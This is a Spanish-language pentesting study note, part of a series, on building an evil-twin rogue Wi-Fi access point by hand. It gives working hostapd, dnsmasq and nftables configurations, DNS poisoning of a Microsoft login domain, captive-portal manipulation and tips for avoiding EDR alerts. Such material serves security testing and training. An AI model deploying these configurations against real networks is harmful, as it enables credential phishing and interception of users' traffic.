---
tags:
  - Wi-Fi/Evil-Twin
  - Pentesting/Explotacion
Descripción: "La pila completa de un AP hostil montada a mano: hostapd, dnsmasq, direccionamiento, nftables y las cinco cosas que fallan siempre"
Fecha de actualización: 2026-12-16
Nota previa: "[[04 - Frameworks automatizados y cuál usar]]"
Nota siguiente: "[[06 - Del AP hostil al MITM]]"
Area: "[[Evil Twin.base|Evil Twin]]"
---

Todos los frameworks montan la misma pila. Montarla a mano una vez es lo que permite diagnosticar cuando un menú dice *"attack failed"* y nada más. <mark style="background: #ADCCFFA6;">Son cuatro piezas: la radio, el direccionamiento, la resolución de nombres y el reenvío</mark>, y cada una falla de una forma distinta y reconocible.

```mermaid
graph LR
    A["Cliente"] -->|"802.11"| B["hostapd<br/>wlan1"]
    B -->|"DHCP"| C["dnsmasq<br/>IP + gateway + DNS"]
    C -->|"DNS"| D["dnsmasq<br/>resuelve o miente"]
    B -->|"IP"| E["nftables<br/>NAT o bloqueo"]
    E -->|"salida"| F["eth0 / wwan0<br/>o nada"]
```

# 1 · La radio

```config
interface=wlan1
driver=nl80211
ssid=CorpWiFi
hw_mode=g
channel=6
ieee80211n=1
wmm_enabled=1

wpa=2
wpa_key_mgmt=WPA-PSK
rsn_pairwise=CCMP
wpa_passphrase=loquesea
```

| Parámetro | Error que evita |
| --------- | --------------- |
| `driver=nl80211` | Sin esto, `hostapd` intenta el driver antiguo y no arranca |
| `hw_mode` | `g` para 2,4 GHz, `a` para 5 y 6 GHz. **No** es "velocidad" |
| `ieee80211n=1` | Sin HT, el AP anuncia tasas de 2007 y los clientes modernos lo evitan |
| `wmm_enabled=1` | **Requisito** de 802.11n: sin él, `ieee80211n` no surte efecto |
| `channel` | Debe coincidir con el canal real; un twin en otro canal no compite |

> [!warning]+ El error que más tiempo cuesta: el gestor de red
> `NetworkManager` o `wpa_supplicant` tienen la interfaz tomada y `hostapd` falla con un mensaje poco claro. La secuencia correcta:
> ```shell-session
> $ sudo nmcli device set wlan1 managed no
> $ sudo rfkill unblock wifi
> $ sudo ip link set wlan1 down && sudo ip link set wlan1 up
> ```
> Y el diagnóstico universal cuando algo no va: **`hostapd -dd hostapd.conf`**. <mark style="background: #FF5582A6;">Dos `-d` muestran la negociación trama a trama</mark>, incluido por qué un cliente concreto se desasocia. Ningún framework da eso.

# 2 · El direccionamiento

`hostapd` **no** reparte IP. Sin esto, el cliente se asocia, se queda en `169.254.x.x` y parece que el ataque no funciona.

```shell-session
$ sudo ip addr add 10.0.0.1/24 dev wlan1
$ sudo ip link set wlan1 up
```

```config
interface=wlan1
bind-interfaces
except-interface=lo
dhcp-range=10.0.0.50,10.0.0.150,12h
dhcp-option=3,10.0.0.1
dhcp-option=6,10.0.0.1
log-queries
log-dhcp
```

| Línea | Qué hace |
| ----- | -------- |
| `bind-interfaces` | **Sólo** escucha en `wlan1`; sin ella, `dnsmasq` choca con el resolvedor del sistema |
| `dhcp-option=3` | Router/gateway |
| `dhcp-option=6` | Servidor DNS: **la pieza que hace posible el MITM de nombres** |
| `log-queries`, `log-dhcp` | Registro; es tu evidencia para el informe |

<mark style="background: #8000E1A6;">La opción 6 es donde se gana el ataque</mark>: el cliente acepta el DNS que le da el DHCP sin cuestionarlo, y a partir de ahí todo nombre que resuelva pasa por el atacante.

# 3 · Mentir en el DNS

Para un portal, se redirige **todo**:

```config
address=/#/10.0.0.1
```

`/#/` es el comodín de `dnsmasq` para *cualquier dominio*. Eso es el "DNS blackhole" de `airgeddon`. Para un ataque dirigido, mejor envenenar sólo lo necesario:

```config
address=/portal.acme.com/10.0.0.1
address=/login.microsoftonline.com/10.0.0.1
server=1.1.1.1
```

<mark style="background: #FFB8EBA6;">Redirigir todo es más ruidoso de lo que parece</mark>: rompe las comprobaciones de conectividad del sistema operativo de una forma que los clientes modernos detectan y muestran como "sin Internet", y además revienta las actualizaciones y la telemetría, lo que genera alertas en el EDR del endpoint. Un envenenamiento selectivo con `server=` para el resto deja la red funcionando y pasa mucho más desapercibido.

# 4 · Detección de portal cautivo

Los sistemas operativos comprueban si hay portal pidiendo una URL conocida y mirando la respuesta:

| Sistema | URL | Respuesta esperada |
| ------- | --- | ------------------ |
| Android | `connectivitycheck.gstatic.com/generate_204` | **204** sin cuerpo |
| Windows | `www.msftconnecttest.com/connecttest.txt` | El texto `Microsoft Connect Test` |
| Apple | `captive.apple.com/hotspot-detect.html` | HTML con `Success` |
| Linux (NM) | `nmcheck.gnome.org` | `NetworkManager is online` |

```mermaid
graph TD
    A["Cliente comprueba<br/>la URL conocida"] --> B{"¿Respuesta<br/>esperada?"}
    B -->|Sí| C["'Conectado'<br/>Sin portal"]
    B -->|302 o HTML distinto| D["'Es necesario iniciar sesión'<br/>Abre el navegador cautivo"]
    B -->|Sin respuesta| E["'Sin acceso a Internet'<br/>NO abre nada"]
```

<mark style="background: #FFB86CA6;">La diferencia entre la rama D y la E decide si el portal se abre solo o el usuario ni lo ve</mark>. Para que el navegador cautivo salte hay que **responder** a esas URL con una redirección, no bloquearlas. Para que **no** salte —porque se quiere MITM silencioso, no portal— hay que responderlas correctamente y dejarlas pasar.

```config
# Portal: que salte el navegador cautivo
address=/connectivitycheck.gstatic.com/10.0.0.1
address=/msftconnecttest.com/10.0.0.1
address=/captive.apple.com/10.0.0.1
```

```config
# MITM silencioso: que NO salte
server=/connectivitycheck.gstatic.com/1.1.1.1
server=/msftconnecttest.com/1.1.1.1
server=/captive.apple.com/1.1.1.1
```

# 5 · Reenvío y NAT

Con salida a Internet, que es lo que hace el ataque creíble:

```shell-session
$ sudo sysctl -w net.ipv4.ip_forward=1
$ sudo nft add table ip evil
$ sudo nft 'add chain ip evil post { type nat hook postrouting priority 100 ; }'
$ sudo nft add rule ip evil post oifname "eth0" masquerade
```

Sin salida —portal hostil, o cuando no se quiere exponer la red del cliente— basta no habilitar el reenvío. Es lo que hace `berate_ap -n`.

> [!danger]+ IPv6 es la fuga que arruina el MITM
> Habilitar sólo `net.ipv4.ip_forward` deja IPv6 sin tocar, y un cliente con IPv6 operativo **resuelve y navega por fuera del MITM**. Los nombres se resuelven por el DNS anunciado en los RA, no por la opción 6 del DHCPv4.
> ```shell-session
> $ sudo sysctl -w net.ipv6.conf.wlan1.accept_ra=0
> $ sudo nft add rule ip6 evil6 fwd drop
> ```
> <mark style="background: #FF5582A6;">Si el MITM "funciona a medias" y hay tráfico que no se ve, lo primero que hay que mirar es IPv6</mark>. El tratamiento ofensivo del propio IPv6 está en [[03 - IPv6 - RA spoofing y DHCPv6 con mitm6]].

# Checklist de diagnóstico

La versión operativa de esta tabla, con la señal literal de cada fallo, está en [[12 - Playbook del evil twin]].

| Síntoma | Causa casi segura |
| ------- | ----------------- |
| `hostapd` no arranca | Interfaz gestionada por NM, o `rfkill` |
| El cliente se asocia y se cae | Mirar `hostapd -dd`; a menudo cifrado incompatible |
| Cliente con `169.254.x.x` | `dnsmasq` no escucha en `wlan1`, o falta la IP en la interfaz |
| Cliente con IP pero sin resolver | Falta `dhcp-option=6`, o `dnsmasq` no responde |
| Resuelve pero no navega | `ip_forward` o la regla de `masquerade` |
| Navega pero no se ve el tráfico | **IPv6**, o DoH en el navegador |
| El portal no salta | Las URL de detección no se están respondiendo |

La penúltima fila tiene un segundo culpable que crece cada año: <mark style="background: #FFB8EBA6;">**DNS sobre HTTPS**</mark>. Chrome y Firefox resuelven por su cuenta contra un resolvedor propio por HTTPS, ignorando la opción 6. Bloquear el puerto 443 hacia los resolvedores conocidos los degrada a DNS clásico, pero es una lista que hay que mantener y que algunos navegadores tratan como señal de red hostil.

> [!info]+ Fuentes de esta nota
> Parámetros de `hostapd` (`driver`, `hw_mode`, `ieee80211n`, `wmm_enabled`, `wpa*`), del [`hostapd.conf`](https://github.com/sensepost/hostapd-mana/blob/2.12/hostapd/hostapd.conf) de hostap 2.12. Sintaxis de `dnsmasq` (`address=/#/`, `dhcp-option`, `bind-interfaces`), de su [página de manual](https://thekelleys.org.uk/dnsmasq/docs/dnsmasq-man.html). URL de detección de portal cautivo verificadas contra la documentación de cada fabricante. El nombre *"DNS blackhole"* y la pila `Hostapd + DHCP + DoS + Dnsspoff + Lighttpd`, de la [página de Features de airgeddon](https://github.com/v1s1t0r1sh3r3/airgeddon/wiki/Features).
